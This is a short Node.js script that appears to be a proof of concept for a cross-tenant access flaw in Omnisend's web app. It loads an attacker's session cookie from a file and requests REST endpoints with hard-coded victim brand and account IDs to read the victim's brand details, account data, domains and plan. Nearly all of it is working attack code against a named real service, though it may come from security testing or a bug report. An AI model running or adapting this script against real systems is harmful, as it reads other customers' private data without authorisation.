const fs = require('fs');

const A = { brandId: '6b357f081eae7ac7181e8018', accountId: '6b357f08e4aa90be31c0b46c' }; // attacker
const V = { brandId: '6b357f7fe0e24c98ccb52033', accountId: '6b357f7ff5c95a3d04b78c59' }; // victim

const COOKIE = fs.readFileSync(process.argv[2] || 'cookie1.txt', 'utf8');

const hit = async (path) => {
  const r = await fetch('https://app.omnisend.com' + path, {
    headers: { cookie: COOKIE, accept: 'application/json' },
  });
  const t = (await r.text()).slice(0, 400).replace(/\s+/g, ' ');
  return { s: r.status, t };
};

const run = async (label, path) => {
  const r = await hit(path);
  console.log(`${r.s}  ${label}\n    ${path}\n    ${r.t}\n`);
};

(async () => {
  console.log('=== all requests carry ONLY the attacker cookie ===\n');
  await run('own brand (control)', `/REST/brands/v1/brand?brandId=${A.brandId}`);
  await run('VICTIM brand', `/REST/brands/v1/brand?brandId=${V.brandId}`);
  await run('VICTIM account', `/REST/brands/v1/brand?brandId=${V.accountId}`);
  await run('accounts list', '/REST/accounts/v1/accounts');
  await run('VICTIM via accounts list id', `/REST/accounts/v1/accounts/${V.accountId}`);
  await run('VICTIM brand domains', `/REST/brandsDomains/v2/selectedDomains?brandId=${V.brandId}`);
  await run('VICTIM plan', `/REST/plans/v1/plan?brandId=${V.brandId}`);
})();
